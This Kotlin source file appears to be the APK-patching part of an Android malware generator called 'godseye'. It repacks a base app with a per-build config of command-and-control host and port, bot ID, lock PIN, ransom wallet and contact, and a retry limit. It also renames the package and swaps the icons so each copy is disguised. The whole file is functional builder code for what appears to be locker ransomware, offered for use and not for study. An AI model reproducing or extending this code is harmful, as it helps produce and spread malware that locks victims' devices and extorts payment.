// language: Kotlin, file: ApkPatcher.kt, target: Android (generator)
package com.godseye.generator

import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.FilterOutputStream
import java.io.OutputStream
import java.util.zip.CRC32
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream
import java.util.zip.ZipOutputStream

object ApkPatcher {

    fun patch(baseApk: ByteArray, spec: PatchSpec, cacheDir: File): ByteArray {
        val cfgBytes = buildConfigJson(spec).toByteArray(Charsets.UTF_8)
        val outBuf = ByteArrayOutputStream(baseApk.size + 2048)
        val counting = CountingOutputStream(outBuf)

        ZipInputStream(baseApk.inputStream()).use { zin ->
            ZipOutputStream(counting).use { zout ->
                var e = zin.nextEntry
                while (e != null) {
                    val name = e.name
                    var data = zin.readBytes()

                    when {
                        name == "assets/config.json" -> data = cfgBytes

                        name == "AndroidManifest.xml" ->
                            data = ManifestPatch.patch(data, spec)

                        name.startsWith("classes") && name.endsWith(".dex") &&
                                spec.pkgName.isNotBlank() ->
                            data = DexRename.rename(data, spec.pkgName)

                        name.endsWith(".png") && spec.iconSet.isNotEmpty() -> {
                            val bucket = spec.iconSet.keys.firstOrNull { name.startsWith(it) }
                            if (bucket != null) data = spec.iconSet[bucket]!!
                        }
                    }

                    val entry = ZipEntry(name)
                    entry.time = e.time
                    if (e.method == ZipEntry.STORED) {
                        entry.method = ZipEntry.STORED
                        entry.size = data.size.toLong()
                        entry.compressedSize = data.size.toLong()
                        entry.crc = crc32(data)
                        val align = if (name.endsWith(".so")) 4096 else 4
                        val nameBytes = name.toByteArray(Charsets.UTF_8).size
                        val headerBase = counting.count + 30L + nameBytes
                        val pad = ((align - (headerBase % align)) % align).toInt()
                        if (pad > 0) entry.extra = ByteArray(pad)
                    } else {
                        entry.method = ZipEntry.DEFLATED
                    }

                    zout.putNextEntry(entry)
                    zout.write(data)
                    zout.closeEntry()
                    zin.closeEntry()
                    e = zin.nextEntry
                }
            }
        }
        return outBuf.toByteArray()
    }

    private fun buildConfigJson(spec: PatchSpec): String {
        return JSONObject()
            .put("c2_host", spec.c2Host)
            .put("c2_port", spec.c2Port)
            .put("scheme", spec.scheme)
            .put("bot_id", spec.botId)
            .put("gen_id", spec.genId)
            .put("token_hash", spec.tokenHash)
            .put("lock_pin", spec.lockPin)
            .put("wallet", spec.wallet)
            .put("contact", spec.contact)
            .put("max_tries", spec.maxTries)
            .put("version_name", spec.versionName)
            .toString()
    }

    private fun crc32(data: ByteArray): Long {
        val c = CRC32()
        c.update(data)
        return c.value
    }

    private class CountingOutputStream(out: OutputStream) : FilterOutputStream(out) {
        var count: Long = 0L
            private set

        override fun write(b: Int) {
            out.write(b)
            count++
        }

        override fun write(b: ByteArray, off: Int, len: Int) {
            out.write(b, off, len)
            count += len
        }
    }
}